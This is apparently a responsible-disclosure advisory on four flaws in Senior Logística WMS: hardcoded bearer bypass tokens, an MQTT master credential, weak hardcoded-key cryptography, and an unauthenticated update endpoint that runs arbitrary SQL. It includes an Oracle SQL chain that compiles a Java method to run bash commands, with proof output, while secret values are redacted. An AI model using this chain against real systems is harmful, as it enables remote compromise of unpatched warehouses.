---
title: "Hardcoded Credentials to Pre-Auth RCE in Senior WMS"
description: "Four vulnerabilities in Senior Logística WMS — from hardcoded authentication bypass tokens to a full pre-authentication remote code execution chain — found through static and dynamic analysis of a public Docker image."
seoTitle: "Senior WMS: Hardcoded Credentials to Pre-Auth RCE (CVSS 10.0)"
seoDescription: "Four vulnerabilities in Senior Logística WMS, from hardcoded authentication tokens to unauthenticated RCE, found by decompiling a public Docker image."
pubDate: 2026-12-03
severity: "Critical"
tags: ["CVE", "Hardcoded Credentials", "RCE", "Java", "Oracle", "Responsible Disclosure"]
---

## Overview

Senior Logística WMS is a warehouse management system developed by [Senior Sistemas](https://www.senior.com.br/), one of Brazil's largest enterprise software companies. During analysis of a publicly available Docker image (`seniorlogistica/wms-backend`, public on Docker Hub with 65,000+ pulls), I identified four vulnerabilities that, chained together, allow an unauthenticated remote attacker to achieve full operating-system compromise.

All four were confirmed by the vendor and patched in versions **8.12.8.340** and **8.12.8.341**. CVE IDs are pending assignment via MITRE.

| ID | Vulnerability | CWE | CVSS 4.0 |
|----|--------------|-----|----------|
| CAN-2026-2039334 | Pre-Auth RCE via Update Subsystem | CWE-306 | 10.0 Critical |
| CAN-2026-2039781 | Hardcoded Authentication Bypass Tokens | CWE-798 | 9.3 Critical |
| CAN-2026-2039780 | MQTT Broker Hardcoded Master Credential | CWE-798 | 8.8 High |
| CAN-2026-2039335 | Weak Cryptography with Hardcoded Key | CWE-327 | 8.2 High |

> Literal key material (tokens, passwords, salts) is redacted throughout. Unpatched instances still exist in production; the goal here is to explain the class of flaw, not to ship a copy-paste exploit.

## Methodology

The entire attack surface was reconstructed from static and dynamic analysis of the public Docker image — no production system was ever touched. The image ships the full backend as a set of Java archives:

- `wms-server-8.12.8.292.jar` — REST layer, authentication filter, update orchestration
- `wms-atualizador-2.2.25.jar` — update file parsing and execution
- `wms-print-messaging-server-2.0.4.jar` — embedded MQTT broker
- `wms-core-2.0.6.jar` — shared utilities, including the crypto routines

Decompiling these (and in several cases executing the shipped classes directly against a local Oracle XE instance via reflection) was enough to confirm every finding end-to-end.

## 1. Hardcoded Authentication Bypass Tokens

**CWE-798 · CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H → 9.3 Critical**

The REST authentication filter, `br.srv.silt.wmsenterprise.server.support.configuration.JerseyAuthenticationFilter`, validates bearer tokens in `validateToken()`. Before any session lookup occurs, it short-circuits on two hardcoded string literals:

```java
private void validateToken(String token) throws Exception {
    if ("[REDACTED_B64_1]".equals(token) || "[REDACTED_B64_2]".equals(token)) {
        return;                         // ← early return bypasses all validation
    }
    if (!TsunamiMain.getInstance().getSessionControl().isLogIn(token)) {
        throw new DefaultClientException("Unauthorized");
    }
    // ...
}
```

The two literals are Base64 strings that decode to static client-type identifiers (a handheld collector device and the web front-end). Sending either as `Authorization: Bearer <token>` returns normally and the request is served with full session privileges.

The same `filter()` method contains a secondary bypass: any request whose path begins with `rest/`, `api-docs`, `openapi`, or `swagger-ui` also returns early, exposing the API documentation surface without authentication.

**Reachable surface:** ~2,483 REST endpoints under `/webresources/*`, including:

- `/webresources/UsuarioService/*` — user administration
- `/webresources/AcompanhamentoSaidaNotaFiscalCRUD/*` — invoice shipment tracking
- `/webresources/DepositanteCRUD/*` — tenant (depositor) data
- `/webresources/AtualizacaoService/*` — the update orchestration used in finding #4

**Verification:** invoking the real filter from the shipped JAR via reflection, an invalid token reaches the `isLogIn()` path (throwing because `SessionControl` is uninitialised in the harness), while each magic token returns with no exception — confirming the bypass branch is the only control-flow difference.

## 2. MQTT Broker Hardcoded Master Credential

**CWE-798 · CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:L/VA:L → 8.8 High**

Senior WMS embeds a Moquette MQTT broker for communication with printing peripherals. The authentication wrapper, `MQTTServerAuthenticationWrapper.checkValid()`, grants a master account by comparing the supplied password against a hardcoded ciphertext:

```java
public boolean checkValid(String clientId, String username, byte[] password) {
    if (SERVER_MAIN_CLIENT.equalsIgnoreCase(clientId)) {
        return SERVER_MAIN_CLIENT.equalsIgnoreCase(username)
            && decrypt("[REDACTED_CIPHERTEXT]").equals(decrypt(password));
    }
    return this.interfaceAuth.authUser(username, decrypt(new String(password, UTF_8)));
}
```

Because `decrypt()` is deterministic, an attacker does not even need to recover the plaintext — replaying the hardcoded ciphertext as the raw password byte array satisfies the equality check. Worse, the broker's authorization policy applies no topic scoping:

```java
private IAuthorizatorPolicy authorizatorPolicy = new IAuthorizatorPolicy() {
    public boolean canWrite(Topic topic, String user, String client) { return true; }
    public boolean canRead(Topic topic, String user, String client)  { return true; }
};
```

The broker binds on `0.0.0.0`. Any network-reachable attacker therefore gains full read/write on every topic — intercepting print jobs (invoices, shipping labels, warehouse metadata) and injecting forged status/acknowledgement messages that WMS business logic trusts. In multi-tenant deployments this crosses tenant boundaries.

Notably, the plaintext of this credential is reused elsewhere (see finding #4) — a single leaked constant spanning two unrelated security boundaries.

## 3. Weak Cryptography with Hardcoded Key

**CWE-327 · CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:N/VC:H/VI:N/VA:N/SC:H → 8.2 High**

`br.com.senior.core.util.Encriptador` is the generic utility used to protect secrets at rest — most importantly database connection passwords. Its static initialiser is a textbook example of broken crypto:

```java
private static final String ALGORITHM = "PBEWithMD5AndDES";   // 56-bit DES + MD5, deprecated

static {
    SecretKeyFactory skf = SecretKeyFactory.getInstance(ALGORITHM);
    byte[] salt = new byte[] { /* [REDACTED] 8 hardcoded bytes */ };
    ps = new PBEParameterSpec(salt, 20);                       // 20 iterations
    ks = new PBEKeySpec("[REDACTED_76_CHAR_PASSWORD]".toCharArray());
    skey = skf.generateSecret(ks);
}
```

The algorithm is deprecated, the salt and PBE password are hardcoded, and the KDF runs only 20 iterations (modern guidance is ≥600,000 for PBKDF2). Since the JAR ships publicly and the key material is identical across every installation, any value this utility ever encrypted can be decrypted offline. Recovering a stored DB password requires access to the encrypted blob on the host filesystem (`connection.properties`), which is why this is rated High (local vector) rather than Critical.

## 4. Pre-Auth Remote Code Execution via Update Subsystem

**CWE-306 · CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:H/SI:H/SA:H → 10.0 Critical**

The update subsystem combines three independent flaws into unauthenticated RCE.

**(a) No authentication.** `AtualizacaoServiceJerseyHandler` exposes the update lifecycle over REST with authentication explicitly disabled:

```java
@RestNoAuthentication          // ← no auth required
@Singleton
@Path("AtualizacaoService")
public class AtualizacaoServiceJerseyHandler {
    @Path("createUpdateController") @POST
    public void createUpdateController(/* fileName, logFileName */) { ... }

    @Path("startUpdate") @POST
    public void startUpdate(/* updateKey */) { ... }
}
```

**(b) Hardcoded update-file key.** The encryption password for update packages is hardcoded in `AtualizacaoServiceImpl`, and it is the same plaintext as the MQTT master credential from finding #2:

```java
this.updateController
    .setDataSource(getDataSource())
    .scanFile(getUploedUpdateFile(fileName), "[REDACTED_KEY]")   // hardcoded
    .generateLog(getLogFile(logFileName));
```

Decryption uses Jasypt's `BasicTextEncryptor` (again PBE/MD5/DES), so anyone with the JAR can forge a package the server will accept. The update file is JSON with encrypted fields, validated loosely:

```java
public void validate() {
    if (!"WMS".equals(this.word)) {                 // a field must decrypt to "WMS"
        throw new DecryptionImpossibleInvalidPasswordException();
    }
    if (this.updateObjects.size() != Integer.parseInt(this.contentSize)) {
        throw new UpdateErrorException(...);        // declared count must match
    }
}
```

**(c) Unsanitised SQL execution.** Each decrypted update object is passed straight to the Oracle driver with escape processing disabled:

```java
private void executeOnDB(UpdateObject updateObject) throws SQLException {
    Statement statement = this.dataSource.getConnection().createStatement();
    statement.setEscapeProcessing(false);
    statement.executeUpdate(updateObject.getContent());   // ← arbitrary SQL
}
```

### Chaining to OS command execution

With arbitrary SQL against Oracle running as a DBA-grade user (the shipped image provisions exactly this), escalation to the operating system is a single forged package. Multiple update objects are ordered alphabetically by `objectName` and executed in sequence:

```sql
-- object a1: define a Java method that shells out
CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED "RCE_SHOT" AS
import java.io.*;
public class RCE_SHOT {
  public static String exec(String cmd) throws Exception {
    Process p = Runtime.getRuntime().exec(new String[]{"/bin/bash","-c",cmd});
    // ... capture stdout ...
  }
}
-- object a2: PL/SQL wrapper
CREATE OR REPLACE FUNCTION rce_shot_exec(cmd VARCHAR2) RETURN VARCHAR2
AS LANGUAGE JAVA NAME 'RCE_SHOT.exec(java.lang.String) return java.lang.String';
-- object a3+: execute and persist proof
INSERT INTO RCE_SHOT_PROOF (cmd, output) VALUES ('id', rce_shot_exec('/usr/bin/id'));
```

Driving the shipped `UpdateController` against a lab Oracle XE instance, the chain executed end-to-end and returned:

```
id → uid=54321(oracle) gid=54321(oinstall) groups=54321(oinstall),54322(dba),
     54323(oper),54324(backupdba),54325(dgdba),54326(kmdba),54330(racdba)
```

Full OS command execution as the `oracle` user (DBA group), from a single unauthenticated request — no credentials, no user interaction. The process environment also leaked further secrets, broadening lateral movement (redacted here).

## The Pattern

Each finding is independently exploitable, but together they expose a systemic design problem: **stacked hardcoded secrets**, with one plaintext constant (`[REDACTED]`) serving simultaneously as the MQTT master password and the update-file encryption key. A single leaked value crosses unrelated trust boundaries, and the update subsystem alone yields unauthenticated RCE with zero prerequisites. Finding #1 (the magic tokens) makes every other authenticated surface reachable too, but it is not even required for the worst-case outcome.

## Disclosure Timeline

| Date | Event |
|------|-------|
| 2026-10-31 | Vulnerabilities discovered via analysis of the public Docker image |
| 2026-10-31 | Private disclosure to the vendor with full details and PoCs |
| 2026-11-13 | Follow-up after 13 days without response |
| 2026-11-16 | Escalation to the vendor DPO |
| 2026-11-30 | Vendor confirmed all four vulnerabilities |
| 2026-12-02 | Vendor published fixes and credit in the release notes (8.12.8.340 / 8.12.8.341) |
| 2026-12-03 | CVE IDs submitted to MITRE; public disclosure |

## Remediation

Upgrade to Senior Logística WMS **8.12.8.340** or later (8.12.8.341 for the cryptography fix). Beyond upgrading:

- Rotate every database credential that was protected by the legacy `Encriptador` utility — the old key is public.
- Restrict network exposure of the backend and the MQTT broker to trusted hosts.
- Audit the Oracle instance for unexpected `CREATE JAVA SOURCE` objects.

## Takeaway

In the end, every public Docker image is an open read of your source code. Hardcoded secrets, disabled authentication annotations, and unsanitised SQL are all trivially discoverable once the artifact is public — design your security assuming exactly that.

---

*Responsibly disclosed by Guilherme Mury (kilserv). Senior Sistemas acknowledged the contribution in their official release notes.*
